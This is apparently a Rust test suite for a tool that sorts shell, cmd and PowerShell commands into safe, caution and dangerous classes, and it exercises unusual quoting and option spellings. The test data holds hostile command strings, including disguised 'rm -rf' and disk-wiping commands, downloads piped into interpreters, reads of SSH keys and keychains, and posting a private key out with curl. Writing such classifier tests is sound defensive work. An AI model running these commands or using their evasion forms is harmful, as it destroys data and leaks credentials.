//! The rarer forms of a command that its risk class (section 6, "Command risk
//! classes") must still read right: odd quoting, options in every spelling,
//! and tools seldom used. Every test only classifies text; no command is ever
//! run.

#![allow(clippy::unwrap_used, clippy::expect_used)]

use galamay_node::risk::classify;
use galamay_protocol::wire::CommandClass;
use galamay_protocol::wire::CommandClass::{Caution, Dangerous, Safe};

/// Each command, given as its words, is of `want`.
#[track_caller]
fn all(want: CommandClass, commands: &[&[&str]]) {
    let mut bad = Vec::new();
    for c in commands {
        let args: Vec<String> = c[1..].iter().map(|s| (*s).to_string()).collect();
        let got = classify(c[0], &args);
        if got.class != want {
            bad.push(format!("{c:?}: got {:?} ({})", got.class, got.why));
        }
    }
    assert!(bad.is_empty(), "wanted {want:?}\n{}", bad.join("\n"));
}

/// The same for lines given to a shell.
#[track_caller]
fn lines(shell: [&str; 2], want: CommandClass, texts: &[&str]) {
    let commands: Vec<[&str; 3]> = texts.iter().map(|t| [shell[0], shell[1], *t]).collect();
    let refs: Vec<&[&str]> = commands.iter().map(<[&str; 3]>::as_slice).collect();
    all(want, &refs);
}

const SH: [&str; 2] = ["sh", "-c"];
const CMD: [&str; 2] = ["cmd", "/c"];
const PS: [&str; 2] = ["powershell", "-Command"];

#[test]
fn a_variable_ends_at_its_first_brace_and_what_follows_is_a_command() {
    lines(
        SH,
        Dangerous,
        &[
            "echo ${x:-{a}; rm -rf y }",
            "echo \"${x:-{a}\"; rm -rf y \"}\"",
            "echo ${x:-$${a}; rm -rf y }",
            "echo ${x:-\\${a}; rm -rf y }",
            "echo ${x:-\\}$(rm -rf y)}",
            // Shells do not agree on where these end.
            "echo \"${x:-\"}\"; rm -rf y; echo \"}\"",
            "echo ${x:-'}'; rm -rf y",
            // A brace inside a substitution inside the variable.
            "echo ${x:-$(rm -rf {a,b})}",
            "echo ${x:-`rm -rf a}`}",
            "echo ${x:-${y:-$(rm -rf z)}}",
        ],
    );
    lines(
        SH,
        Safe,
        &[
            "echo ${x:-a} ${y:-${z}} \"${w}\"",
            "echo \"${x:-it's}\"",
            "echo ${x:-{a} b }",
        ],
    );
    lines(
        SH,
        Caution,
        &[
            "echo ${x:-'a b'}",
            "echo ${x:-'a\\b'}",
            "echo ${x:-\"a b\"}",
            "echo ${x:-\\",
            "echo ${x",
        ],
    );
    lines(
        PS,
        Safe,
        &["echo \"${x}\"", "echo ${a`b}", "echo ${C:\\a\\b}"],
    );
}

#[test]
fn what_is_not_closed_is_read_all_the_same() {
    lines(
        SH,
        Dangerous,
        &[
            "echo $(rm -rf x",
            "echo $(echo \\( ); rm -rf x",
            "echo `rm -rf x",
            "echo $((1 + 2); rm -rf x",
            "echo $((`rm -rf x`))",
        ],
    );
    lines(
        SH,
        Safe,
        &["echo $((a + $b))", "echo $((1 + $(ls | wc -l)))"],
    );
    lines(SH, Caution, &["echo $(ls", "echo `ls"]);
    lines(CMD, Caution, &["for %i in (a b do echo %i"]);
}

#[test]
fn a_name_written_with_escapes_is_the_name_it_stands_for() {
    lines(
        SH,
        Dangerous,
        &[
            "$'\\x72m' -rf x",
            "$'\\162\\155' -rf x",
            "$'\\u0072m' -rf x",
            "$'\\U00000072m' -rf x",
            "$'r\\m' -rf x",
            "$\"rm\" -rf x",
        ],
    );
    lines(
        SH,
        Safe,
        &["echo $'a\\x41 \\101 \\u00e9 \\n'", "echo $\"hello\""],
    );
    // A character that is none, and a text without an end.
    lines(
        SH,
        Caution,
        &["echo $'\\xzz'", "echo $'\\0'", "echo $'abc", "echo $'abc\\"],
    );
    lines(PS, Safe, &["echo $'a'", "echo $\"a\""]);
}

#[test]
fn where_a_line_writes_to_is_read_with_its_quotes_and_brackets() {
    lines(
        SH,
        Caution,
        &[
            "(echo x >out)",
            "echo x >&1a",
            "echo x > '$(rm -rf y)'",
            "echo x > '`rm -rf y`'",
            "echo x > 'a b'",
            "echo x > \"a",
            ">out",
        ],
    );
    lines(
        SH,
        Safe,
        &[
            "(echo x >/dev/null)",
            "echo x 2>&1",
            "echo x >/dev/null 2>&1",
        ],
    );
    lines(
        SH,
        Dangerous,
        &["echo x > \"$(rm -rf y)\"", "echo x > `rm -rf y`"],
    );
    lines(CMD, Safe, &["if exist a (echo x >nul)"]);
    lines(
        CMD,
        Caution,
        &[
            "echo x > $a",
            "echo x > 'a",
            "if exist a (echo x >b(c))",
            "if exist a (echo x >b )",
        ],
    );
    lines(CMD, Dangerous, &["if exist a (echo x >nul & rd /s /q y)"]);
    lines(PS, Caution, &["echo x > a`b"]);
}

#[test]
fn a_comment_and_a_line_end_are_those_of_the_shell() {
    lines(
        SH,
        Safe,
        &[
            "echo a\r\necho b",
            "# a\rrm -rf x",
            "echo a # rm -rf x",
            "# a\nls",
        ],
    );
    lines(CMD, Safe, &["echo a\r\necho b"]);
    // PowerShell ends a line, and with it a comment, at a lone return.
    lines(
        PS,
        Dangerous,
        &[
            "# a\rRemove-Item x -Recurse",
            "<# a # b #> Remove-Item x -Recurse",
        ],
    );
    lines(
        PS,
        Safe,
        &[
            "Get-Date # Remove-Item x -Recurse",
            "Get-Date < b",
            "<# Remove-Item x #> Get-Date",
        ],
    );
    lines(PS, Caution, &["Get-Date <# not closed"]);
}

#[test]
fn powershell_takes_typographic_quotes_as_plain_ones() {
    lines(
        PS,
        Dangerous,
        &[
            "Remove-Item \u{2018}a b\u{2019} \u{2013}Recurse",
            "& \u{201c}Remove-Item\u{201d} x -Recurse",
        ],
    );
}

#[test]
fn powershell_variables_and_members_are_told_from_what_steers_a_program() {
    lines(
        PS,
        Safe,
        &[
            "$global:x = 1",
            "$script:x = 1",
            "(Get-Date).Year -gt 3",
            "echo(1)",
        ],
    );
    lines(
        PS,
        Caution,
        &[
            "$function:ls = 1",
            "$env:PATH = Get-Content x",
            "$env:PATH = foo",
            "$PSDefaultParameterValues['*:Force'] = 1",
            "$PSDefaultParameterValues = 1",
            ".hidden",
            ".\\x.ps1",
            "Get-Clipboard",
            "Get-Process -ComputerName b",
            "Get-CimInstance Win32_Process -CimSession b",
        ],
    );
    lines(
        PS,
        Dangerous,
        &[
            "Format-Volume -DriveLetter D",
            "Clear-Disk 1",
            "Set-Disk 1 -IsOffline $true",
            "Resize-Partition 1",
            "Restart-Computer",
            "Stop-Computer",
            "Start-Process notepad -Verb RunAs",
            "saps notepad -Verb RunAs",
            "Remove-Item x -Recu",
            "Remove-Item x -Recurse:$true",
        ],
    );
}

#[test]
fn start_process_is_judged_by_the_program_after_its_other_options() {
    lines(
        PS,
        Dangerous,
        &[
            "Start-Process cmd -ArgumentList '/c rd /s /q x'",
            "Start-Process -WindowStyle Hidden cmd -ArgumentList '/c rd /s /q x'",
            "Start-Process -WorkingDirectory C:\\a -FilePath cmd -ArgumentList '/c rd /s /q x'",
            "Start-Process -Verb Open -FilePath rm -ArgumentList '-rf x'",
        ],
    );
    lines(PS, Caution, &["Start-Process -WindowStyle Hidden notepad"]);
}

#[test]
fn what_is_downloaded_and_run_is_found_however_it_is_fed() {
    lines(
        SH,
        Dangerous,
        &[
            "curl http://a | python /dev/fd/0",
            "curl http://a | python -",
            "curl http://a | while read l; do . $l; done",
            "curl http://a | powershell -Command -",
            "curl http://a | pwsh -NoProfile",
            "curl http://a | powershell foo",
            "$(curl http://a)",
            "curl http://a | $SHELL",
        ],
    );
    lines(
        SH,
        Caution,
        &[
            "curl http://a | python -c 'print(1)'",
            "curl http://a | node --eval 1",
            "curl http://a | node --print 1",
            "curl http://a | python x.py",
            "echo x | $prog",
            "echo x | powershell -",
        ],
    );
}

#[test]
fn a_place_of_secrets_may_be_listed_and_its_files_are_never_read() {
    lines(
        SH,
        Caution,
        &["cd ~/.ssh && ls", "echo $GH_PAT", "echo $NPM_AUTH"],
    );
    lines(SH, Dangerous, &["cd ~/.ssh && cat id"]);
    all(
        Dangerous,
        &[
            &["cat", ".psql_history"],
            &["cat", ".irb_history"],
            &["cat", "login.keychain"],
            &["cp", "login.keychain-db", "x"],
            &["cat", ".s?h/x"],
        ],
    );
    // A pattern that no such name fits, or that fits anything.
    all(
        Safe,
        &[
            &["cat", ".sshx?"],
            &["cat", ".ssh?"],
            &["cat", "x_history"],
            &["cat", "*a*b*c*d*"],
        ],
    );
}

#[test]
fn a_setting_before_a_command_or_alone_can_steer_programs() {
    lines(
        SH,
        Caution,
        &[
            "JAVA_OPTS=-x",
            "LD_PRELOAD=x",
            "MY_OPTIONS=1",
            "PAGER=x git log",
        ],
    );
    lines(SH, Safe, &["x=1", "x=1 y=2", "x+=1", "x[0]=1", "x[i]+=1"]);
    lines(SH, Caution, &["x[=1", "x++1", "1x=1", "x[$i]", "PATH+=:x"]);
    lines(
        SH,
        Dangerous,
        &[
            "a['$(rm -rf x)']=1",
            "a['`rm -rf x`']=1 ls",
            "b=2 a['$(rm -rf x)']=1",
        ],
    );
}

#[test]
fn words_of_control_are_read_past() {
    lines(
        SH,
        Dangerous,
        &[
            "coproc rm -rf x",
            "coproc name { rm -rf x; }",
            "trap 'rm -rf x' EXIT",
            "nice -- rm -rf x",
            "timeout -- 5 rm -rf x",
        ],
    );
    lines(
        SH,
        Safe,
        &[
            "trap",
            "trap x",
            "trap -- - EXIT",
            "trap -p EXIT",
            "coproc ls -l",
        ],
    );
    lines(
        CMD,
        Dangerous,
        &[
            "@ rd /s /q x",
            "@rd /s /q x",
            "rd/s/q x",
            "for /r %i in (*) do del %i",
        ],
    );
    lines(
        CMD,
        Caution,
        &[
            "for %i in (*) do del %i",
            "path C:\\x",
            "set PATH",
            "a1/b",
            "/x",
        ],
    );
    lines(CMD, Safe, &["path", "echo in (x)"]);
}

#[test]
fn a_shell_runs_the_text_of_each_of_its_options() {
    all(
        Dangerous,
        &[
            &["fish", "--command", "rm -rf x"],
            &["fish", "--command=rm -rf x"],
            &["fish", "-crm -rf x"],
            &["fish", "-N", "-C", "rm -rf x"],
        ],
    );
    all(
        Caution,
        &[
            &["fish", "x.fish"],
            &["fish", "-"],
            &["fish", "--command"],
            &["bash", "--rcfile", "x"],
            &["bash", "--rcfile=x"],
        ],
    );
    all(
        Caution,
        &[
            &["cmd", "/c", "\"dir"],
            &["cmd", "/c\"dir"],
            &["powershell", "-?", "x"],
            &["powershell", "-?", "-NoProfile"],
        ],
    );
    all(Safe, &[&["powershell", "-?"], &["pwsh", "-Version"]]);
    all(
        Dangerous,
        &[
            &["powershell", "-Verb", "RunAs"],
            &["powershell", "-v", "x", "Remove-Item", "a", "-Recurse"],
        ],
    );
}

#[test]
fn env_and_time_are_read_past_with_their_options() {
    all(
        Dangerous,
        &[
            &["env", "--unset=X", "rm", "-rf", "x"],
            &["env", "--unset", "X", "rm", "-rf", "x"],
            &["env", "a.b=1", "a[0]=1", "rm", "-rf", "x"],
            &["env", "-u", "X", "rm", "-rf", "x"],
            &["time", "-o", "out", "rm", "-rf", "x"],
        ],
    );
    all(
        Caution,
        &[
            &["time", "-o", "out", "ls"],
            &["time", "--output=out", "ls"],
        ],
    );
    all(Safe, &[&["time", "ls"]]);
}

#[test]
fn an_option_that_starts_another_program_is_never_safe() {
    all(
        Caution,
        &[
            &["ssh", "-F", "x", "h"],
            &["ssh", "-o", "ProxyCommand=nc a 1", "h"],
            &["ssh", "-oLocalCommand=ls", "h"],
            &["scp", "-S", "x", "a", "h:"],
            &["sftp", "-o", "PKCS11Provider=x", "h"],
            &["rpm", "-qa", "--pipe", "x"],
            &["rpm", "--eval", "x"],
            &["rpm", "-q", "--macros=x", "a"],
            &["kubectl", "-s", "http://a", "get", "pods"],
            &["kubectl", "--server=http://a", "get", "pods"],
            &["helm", "--kube-apiserver", "http://a", "list"],
            &["docker", "run", "x"],
            &["podman", "exec", "x", "ls"],
        ],
    );
    all(
        Dangerous,
        &[
            &["git", "-c", "filter.x.clean=y", "status"],
            &["git", "-c", "protocol.ext.allow=always", "log"],
        ],
    );
    // The same reason as for the plain command would let a rule for it through.
    let plain = classify("ssh", &["h".to_string()]);
    let proxy = classify(
        "ssh",
        &["-oProxyCommand=nc a 1".to_string(), "h".to_string()],
    );
    assert_ne!(plain.why, proxy.why);
}

#[test]
fn a_tool_that_mostly_reads_is_caution_when_it_changes_or_shows_the_environment() {
    all(
        Caution,
        &[
            &["hostname", "new"],
            &["hostname", "-F", "x"],
            &["hostname", "-Fx"],
            &["hostname", "-b"],
            &["ss", "-K"],
            &["ss", "-D", "x"],
            &["ss", "--kill"],
            &["ss", "--diag=x"],
            &["wmic", "/append:x", "os", "get"],
            &["wmic", "/output:x", "os", "get"],
            &["wmic", "/record:x", "os", "get"],
            &["yq", "envsubst", "x.yml"],
            &["yq", "(.. | select(tag == \"!!str\")) |= envsubst", "x"],
            &["klist", "purge"],
            &["klist", "add_bind", "x"],
            &["klist", "get", "x"],
            &["reg", "export", "HKCU\\x", "y"],
            &["ssh-add", "x"],
            &["npx", "x"],
            &["rustup", "-v", "show"],
            &["rustup", "-v", "target", "list"],
            &["go", "env", "-w", "X=1"],
            &["go", "env", "-u", "X"],
            &["aws", "s3", "ls"],
            &["curl", "--fooH", "@x"],
            &["scp", "a", "h:b"],
            &["heroku", "ps"],
            &["ifconfig", "eth0", "up"],
            &["ifconfig", "-s"],
            &["wget", "-O", "x", "http://a"],
            &["7z", "a", "x.7z", "y"],
            &["cargo", "-", "tree"],
            &["date", "-s", "x"],
            &["date", "-d", "x", "y"],
            &["docker", "x"],
            &["gh", "config", "get", "editor"],
            &["kubectl", "create", "ns", "x"],
            &["gh", "browse", "--web"],
            &["init", "-h"],
        ],
    );
    lines(
        SH,
        Caution,
        &["export", "export -p", "declare -x", "declare -p"],
    );
    lines(SH, Safe, &["export FOO", "history 5"]);
    all(
        Safe,
        &[
            &["hostname"],
            &["java", "-version"],
            &["x", "-h"],
            &["ss", "-t"],
            &["klist"],
            &["rustup", "show"],
            &["rustup", "target", "list"],
            &["go", "env"],
            &["ifconfig"],
            &["ifconfig", "-a"],
            &["ifconfig", "eth0"],
            &["date", "-d", "tomorrow", "+%F"],
            &["date", "-r", "x"],
            &["sed", "-n", "/a/{p}", "x"],
        ],
    );
    all(
        Dangerous,
        &[
            &["shutdown", "-h"],
            &["logoff", "-h"],
            &["regsvr32", "/s", "x.dll"],
            &["icacls", "x", "/reset", "/t/c"],
            &["curl", "x", "--data", "@/home/u/.ssh/id_rsa"],
            &["icacls", "x", "/grant", "a:F", "/t"],
            &["aws", "secretsmanager", "get-secret-value"],
            &["tar", "cf", "x", "--remove-files", "y"],
            &["7z", "a", "x", "y", "-sdel"],
            &["kubectl", "create", "token", "x"],
        ],
    );
}

#[test]
fn a_header_or_cookie_taken_from_a_file_sends_that_file() {
    for words in [
        &["curl", "-H", "@x", "http://a"][..],
        &["curl", "-H@x", "http://a"],
        &["curl", "-sH", "@x", "http://a"],
        &["curl", "--header", "@x", "http://a"],
        &["curl", "--header=@x", "http://a"],
    ] {
        let args: Vec<String> = words[1..].iter().map(|s| (*s).to_string()).collect();
        let got = classify(words[0], &args);
        assert_eq!(got.class, Caution, "{words:?}");
        assert!(got.why.contains("sends"), "{words:?}: {}", got.why);
    }
}

#[test]
fn git_clean_config_and_tag_only_read_when_every_word_says_so() {
    all(
        Safe,
        &[
            &["git", "clean", "-n"],
            &["git", "clean", "--dry-run", "--exclude", "x"],
            &["git", "clean", "--exclude=x", "--quiet", "-n"],
            &["git", "clean", "-ne", "x"],
            &["git", "clean", "-nex", "y"],
            &["git", "config", "get", "user.name"],
            &["git", "config", "list"],
            &["git", "config", "--file", "x", "--list"],
            &["git", "config", "--type=bool", "--get", "x.y"],
            &["git", "config", "--default=a", "--get", "x.y"],
            &["git", "config", "user.name"],
            &["git", "config", "--global", "user.name"],
            &["git", "config", "--global"],
            &["git", "tag", "--column", "-l"],
            &["git", "tag", "--sort=x", "--format=y"],
            &["git", "tag", "-n5", "v1"],
        ],
    );
    all(
        Caution,
        &[
            &["git", "branch", "-d"],
            &["git", "config", "user.get", "list"],
            &["git", "config", "user.name", "x"],
            &["git", "config"],
            &["git", "tag", "v1"],
            &["git", "tag", "-nx", "v1"],
            &["git", "rm", "-r", "--cached", "x"],
            &["git", "rm", "-rf", "--cached", "x"],
            &["git", "rm", "-r", "x"],
            &["git", "branch", "-D", "x"],
            &["git", "branch", "--delete", "x"],
            &["git", "fsck", "--lost-found"],
            &["git", "diff", "-o", "x"],
        ],
    );
    all(
        Safe,
        &[
            &["git", "grep", "-o", "x"],
            &["git", "log", "-o"],
            &["git", "fsck"],
        ],
    );
    all(
        Dangerous,
        &[
            &["git", "clean", "-nf"],
            &["git", "clean", "-ni"],
            &["git", "clean", "-n", "--force"],
            &["git", "clean", "-fd"],
            &["git", "clean", "-e", "-n"],
            &["git", "rm", "-rf", "x"],
            &["git", "rm", "-r", "--force", "x"],
            &["git", "reflog", "expire", "--expire-unreachable=all"],
            &["git", "reflog", "expire", "--expire-unreachable=now"],
            &["git", "reflog", "--expire-unreachable=now"],
            &["git", "gc", "--prune=now"],
        ],
    );
}

#[test]
fn package_managers_list_change_and_uninstall() {
    all(
        Safe,
        &[
            &["npm", "version"],
            &["npm", "ls"],
            &["npm", "audit"],
            &["pnpm", "ls"],
            &["uv", "pip", "list"],
            &["pip", "list"],
            &["pdm", "tree"],
            &["pip", "config", "list"],
            &["pacman", "-Q"],
            &["pacman", "--query"],
            &["pacman", "-Ss", "x"],
            &["pacman", "-F", "x"],
            &["pacman"],
            &["nix-env", "-q"],
            &["nix-env", "--query"],
            &["dpkg", "-l"],
            &["rpm", "-qa"],
            &["rpm", "-qe", "x"],
            &["brew", "list"],
            &["brew", "config"],
            &["choco", "config", "list"],
        ],
    );
    all(
        Caution,
        &[
            &["npm", "version", "minor"],
            &["yarn", "version"],
            &["yarn", "ls"],
            &["yarn"],
            &["pnpm", "find"],
            &["pnpm", "v"],
            &["npm", "audit", "fix"],
            &["npm", "audit", "--fix"],
            &["npm", "uninstall", "x"],
            &["npm", "--location", "project", "rm", "x"],
            &["npm", "global", "x"],
            &["poetry", "pip", "list"],
            &["conda", "config", "--show", "--remove-key=x"],
            &["brew", "config", "--set=x"],
            &["brew", "config", "--unset=x"],
            &["uv", "tree"],
            &["uv", "pip", "install", "x"],
            &["poetry", "config", "--unset", "x", "list"],
            &["conda", "config", "--remove", "x", "--show"],
            &["conda", "config", "--remove-key", "x", "--show"],
            &["pacman", "-Syu"],
            &["pacman", "-Sys", "x"],
            &["pacman", "-QU"],
            &["pacman", "-Fy"],
            &["nix-env", "-qi", "x"],
            &["nix-env", "-i", "x"],
            &["emerge", "x"],
            &["dpkg", "-i", "x"],
            &["rpm", "-i", "x"],
            &["apt", "config", "--set", "x"],
            &["apt", "config", "--unset=x"],
        ],
    );
    all(
        Dangerous,
        &[
            &["yarn", "global", "remove", "x"],
            &["npm", "--location", "global", "uninstall", "x"],
            &["npm", "rm", "-g", "x"],
            &["pacman", "-R", "x"],
            &["pacman", "--remove", "x"],
            &["nix-env", "-e", "x"],
            &["nix-env", "--uninstall", "x"],
            &["emerge", "-C", "x"],
            &["emerge", "--depclean"],
            &["dpkg", "-r", "x"],
            &["dpkg", "--purge", "x"],
            &["rpm", "-e", "x"],
            &["rpm", "--erase", "x"],
        ],
    );
}

#[test]
fn secrets_of_a_cluster_or_a_state_are_not_a_listing() {
    all(
        Safe,
        &[
            &["kubectl", "get", "secrets"],
            &["kubectl", "get", "secrets", "-o", "name"],
            &["kubectl", "get", "secrets", "--output=wide"],
            &["kubectl", "get", "pods", "-o", "json"],
            &["terraform", "output"],
        ],
    );
    all(
        Dangerous,
        &[
            &["kubectl", "get", "secrets", "--output=json"],
            &["kubectl", "get", "secrets", "--output", "yaml"],
            &["kubectl", "get", "secrets", "-ojson"],
            &["kubectl", "get", "--raw", "/api/v1/secrets"],
            &["kubectl", "get", "secrets", "--template", "x"],
        ],
    );
    for option in ["-raw", "--raw", "-json", "--json", "name"] {
        all(Caution, &[&["terraform", "output", option]]);
    }
}

#[test]
fn network_tools_only_list_when_every_word_does() {
    all(
        Safe,
        &[
            &["iptables", "-L", "-n"],
            &["iptables", "--list", "--numeric"],
            &["ip6tables", "--list-rules"],
            &["nft", "list", "ruleset"],
            &["nft", "-a", "list", "ruleset"],
            &["firewall-cmd", "--zone=public", "--list-all"],
            &["firewall-cmd", "--permanent", "--list-all"],
            &["ip", "addr"],
            &["ip", "link", "show"],
            &["nmcli"],
            &["nmcli", "device"],
            &["nmcli", "dev", "wifi", "list"],
            &["nmcli", "general", "status"],
            &["gh", "auth", "status"],
        ],
    );
    let changes: &[&[&str]] = &[
        &["iptables", "--append", "INPUT"],
        &["iptables", "--list", "--flush"],
        &["iptables", "--table", "nat"],
        &["nft", "-i"],
        &["nft", "-f", "x", "list"],
        &["nft", "-i", "list"],
        &["nft", "list", "-f", "x"],
        &["nft", "--file=x", "list"],
        &["firewall-cmd", "--list-all", "--add-port=1/tcp"],
        &["ip", "link", "show", "set"],
        &["ip", "link", "set", "x", "down"],
        &["ip", "-6"],
        &["nmcli", "--x", "device"],
        &["nmcli", "agent", "all"],
        &["nmcli", "device", "disconnect", "x"],
    ];
    for c in changes {
        let args: Vec<String> = c[1..].iter().map(|s| (*s).to_string()).collect();
        assert_ne!(classify(c[0], &args).class, Safe, "{c:?}");
    }
    all(
        Dangerous,
        &[
            &["nmcli", "-s", "connection", "show", "x"],
            &["nmcli", "--show-secrets", "connection"],
            &[
                "nmcli",
                "connection",
                "modify",
                "x",
                "wifi-sec.password",
                "y",
            ],
            &["gh", "config", "get", "oauth_token"],
            &["gh", "auth", "token"],
        ],
    );
}

#[test]
fn a_launcher_is_judged_by_a_dangerous_line_in_its_options_only() {
    all(
        Dangerous,
        &[
            &["ssh", "h", "rm -rf x"],
            &["ssh", "-o", "ProxyCommand=rm -rf x", "h"],
            &["ssh", "-o", "proxycommand rm -rf x", "h"],
            &["ssh", "-oProxyCommand rm -rf x", "h"],
        ],
    );
    all(
        Dangerous,
        &[&["watch", "--exec=rm -rf x"], &["watch", "-xrm -rf x"]],
    );
    all(
        Caution,
        &[
            &["watch", "--exec=ls -l"],
            &["ssh", "h", "ls -l"],
            &["watch", "-n5", "ls"],
        ],
    );
}

#[test]
fn a_line_with_more_commands_than_are_read_is_dangerous() {
    let many = "a;".repeat(5000);
    lines(SH, Dangerous, &[&many]);
    let subs = "$(a)".repeat(5000);
    lines(SH, Dangerous, &[&format!("echo {subs}")]);
}
